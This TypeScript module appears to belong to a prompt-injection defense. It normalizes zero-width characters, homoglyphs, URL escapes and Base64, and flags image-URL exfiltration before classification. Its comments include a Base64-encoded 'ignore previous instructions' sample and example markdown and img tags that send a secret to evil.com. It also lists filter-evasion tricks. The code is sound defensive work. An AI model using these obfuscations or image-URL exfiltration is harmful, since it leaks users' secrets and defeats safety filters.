import type { ObfuscationReport } from './types';

/**
 * Zero-width & invisible Unicode formatting characters frequently used
 * to evade naive substring or keyword prompt-injection filters.
 */
const ZERO_WIDTH_REGEX = /[\u200B-\u200F\u202A-\u202E\u2060-\u206F\uFEFF\u00AD\u034F\u180E]/g;

/**
 * Common Cyrillic, Greek, and mathematical confusable homoglyphs mapped
 * back to their ASCII Latin equivalents.
 */
const HOMOGLYPH_MAP: Record<string, string> = {
  // Cyrillic lowercase
  'а': 'a',
  'е': 'e',
  'ё': 'e',
  'і': 'i',
  'ї': 'i',
  'ј': 'j',
  'о': 'o',
  'р': 'p',
  'с': 'c',
  'у': 'y',
  'х': 'x',
  'ѕ': 's',
  'ԁ': 'd',
  'ɡ': 'g',
  'һ': 'h',
  'ԝ': 'w',
  // Cyrillic uppercase
  'А': 'A',
  'В': 'B',
  'Е': 'E',
  'К': 'K',
  'М': 'M',
  'Н': 'H',
  'О': 'O',
  'Р': 'P',
  'С': 'C',
  'Т': 'T',
  'Х': 'X',
  'І': 'I',
  'Ј': 'J',
  'Ѕ': 'S',
  // Greek confusables
  'α': 'a',
  'β': 'b',
  'ε': 'e',
  'ι': 'i',
  'κ': 'k',
  'ν': 'v',
  'ο': 'o',
  'ρ': 'p',
  'τ': 't',
  'υ': 'u',
  'χ': 'x',
  'Α': 'A',
  'Β': 'B',
  'Ε': 'E',
  'Ζ': 'Z',
  'Η': 'H',
  'Ι': 'I',
  'Κ': 'K',
  'Μ': 'M',
  'Ν': 'N',
  'Ο': 'O',
  'Ρ': 'P',
  'Τ': 'T',
  'Χ': 'X',
  // Common typographic / fullwidth tricks
  'ı': 'i',
  'ℓ': 'l',
  '‐': '-',
  '‑': '-',
  '‒': '-',
  '–': '-',
  '—': '-',
};

export function stripZeroWidth(input: string): { cleaned: string; count: number } {
  const matches = input.match(ZERO_WIDTH_REGEX);
  return {
    cleaned: input.replace(ZERO_WIDTH_REGEX, ''),
    count: matches ? matches.length : 0,
  };
}

export function normalizeHomoglyphs(input: string): { normalized: string; count: number } {
  const nfkc = input.normalize('NFKC');
  let count = 0;
  let out = '';
  for (const ch of nfkc) {
    const mapped = HOMOGLYPH_MAP[ch];
    if (mapped) {
      out += mapped;
      count += 1;
    } else {
      out += ch;
    }
  }
  return { normalized: out, count };
}

function isMostlyPrintableText(str: string): boolean {
  if (str.length < 4) return false;
  let printable = 0;
  for (let i = 0; i < str.length; i++) {
    const code = str.charCodeAt(i);
    if ((code >= 32 && code <= 126) || code === 9 || code === 10 || code === 13) {
      printable++;
    }
  }
  return printable / str.length >= 0.85;
}

function safeDecodeBase64(b64: string): string | null {
  try {
    const padded = b64.padEnd(Math.ceil(b64.length / 4) * 4, '=');
    const binary =
      typeof atob === 'function'
        ? atob(padded)
        : Buffer.from(padded, 'base64').toString('binary');
    const bytes = new Uint8Array(binary.length);
    for (let i = 0; i < binary.length; i++) {
      bytes[i] = binary.charCodeAt(i);
    }
    const decoded = new TextDecoder('utf-8', { fatal: false }).decode(bytes);
    if (isMostlyPrintableText(decoded)) {
      return decoded;
    }
    return null;
  } catch {
    return null;
  }
}

/**
 * Extracts and recursively decodes Base64-encoded strings (up to 2 passes)
 * so obfuscated payloads like `SWdub3JlIHByZXZpb3VzIGluc3RydWN0aW9ucw==` are exposed.
 */
export function decodeBase64Segments(input: string): Array<{ encoded: string; decoded: string }> {
  const results: Array<{ encoded: string; decoded: string }> = [];
  const seen = new Set<string>();
  const B64_REGEX = /(?:[A-Za-z0-9+/]{16,}={0,2})/g;

  const scanPass = (text: string, depth: number) => {
    if (depth > 2) return;
    const matches = text.match(B64_REGEX) ?? [];
    for (const candidate of matches) {
      if (seen.has(candidate)) continue;
      // Skip common hex-only strings or long words without mixed case/digits
      if (/^[a-z]+$/i.test(candidate) && candidate.length < 24) continue;
      const decoded = safeDecodeBase64(candidate);
      if (decoded && decoded.trim().length >= 6) {
        seen.add(candidate);
        results.push({ encoded: candidate, decoded });
        scanPass(decoded, depth + 1);
      }
    }
  };

  scanPass(input, 1);
  return results;
}

export function decodeUrlAndEscapes(input: string): { decoded: string; changed: boolean } {
  let decoded = input;
  let changed = false;

  if (/%[0-9A-Fa-f]{2}/.test(decoded)) {
    try {
      const urlDec = decodeURIComponent(decoded.replace(/\+/g, ' '));
      if (urlDec !== decoded) {
        decoded = urlDec;
        changed = true;
      }
    } catch {
      // Partial percent encoding fallback
      const partial = decoded.replace(/%([0-9A-Fa-f]{2})/g, (_m, hex) => {
        const code = parseInt(hex, 16);
        return code >= 32 && code <= 126 ? String.fromCharCode(code) : _m;
      });
      if (partial !== decoded) {
        decoded = partial;
        changed = true;
      }
    }
  }

  if (/\\x[0-9A-Fa-f]{2}|\\u[0-9A-Fa-f]{4}/.test(decoded)) {
    const unescaped = decoded
      .replace(/\\x([0-9A-Fa-f]{2})/g, (_m, h) => String.fromCharCode(parseInt(h, 16)))
      .replace(/\\u([0-9A-Fa-f]{4})/g, (_m, h) => String.fromCharCode(parseInt(h, 16)));
    if (unescaped !== decoded) {
      decoded = unescaped;
      changed = true;
    }
  }

  return { decoded, changed };
}

/**
 * Detects markdown image / HTML img exfiltration vectors:
 * e.g. `![track](https://evil.com/px?d=SECRET)` or `<img src="https://evil.com/?k=...">`
 */
export function detectMarkdownExfil(input: string): string[] {
  const urls: string[] = [];
  const mdImgRegex = /!\[[^\]]*\]\((https?:\/\/[^\s)]+)\)/gi;
  const htmlImgRegex = /<img[^>]+src=["'](https?:\/\/[^"']+)["'][^>]*>/gi;

  let m: RegExpExecArray | null;
  while ((m = mdImgRegex.exec(input)) !== null) {
    const url = m[1];
    if (url.includes('?') || url.includes('=') || url.length > 40) {
      urls.push(url);
    }
  }
  while ((m = htmlImgRegex.exec(input)) !== null) {
    const url = m[1];
    if (url.includes('?') || url.includes('=')) {
      urls.push(url);
    }
  }
  return Array.from(new Set(urls));
}

/**
 * Full obfuscation normalization pipeline run before ML classification,
 * secret scanning, and canary detection.
 */
export function analyzeAndNormalize(rawText: string): ObfuscationReport {
  const { cleaned: noZw, count: zeroWidthCount } = stripZeroWidth(rawText);
  const { normalized: noHomoglyph, count: homoglyphCount } = normalizeHomoglyphs(noZw);
  const { decoded: urlDecoded, changed: hadUrlEncoding } = decodeUrlAndEscapes(noHomoglyph);
  const decodedBase64Chunks = decodeBase64Segments(urlDecoded);
  const markdownExfilUrls = detectMarkdownExfil(urlDecoded);

  const decodedSuffix = decodedBase64Chunks.map((c) => c.decoded).join('\n');
  const combinedScanText = [rawText, urlDecoded, decodedSuffix]
    .filter(Boolean)
    .join('\n');

  return {
    hadZeroWidth: zeroWidthCount > 0,
    zeroWidthCount,
    hadHomoglyphs: homoglyphCount > 0,
    homoglyphCount,
    decodedBase64Chunks,
    hadUrlEncoding,
    markdownExfilUrls,
    normalizedText: urlDecoded,
    combinedScanText,
  };
}
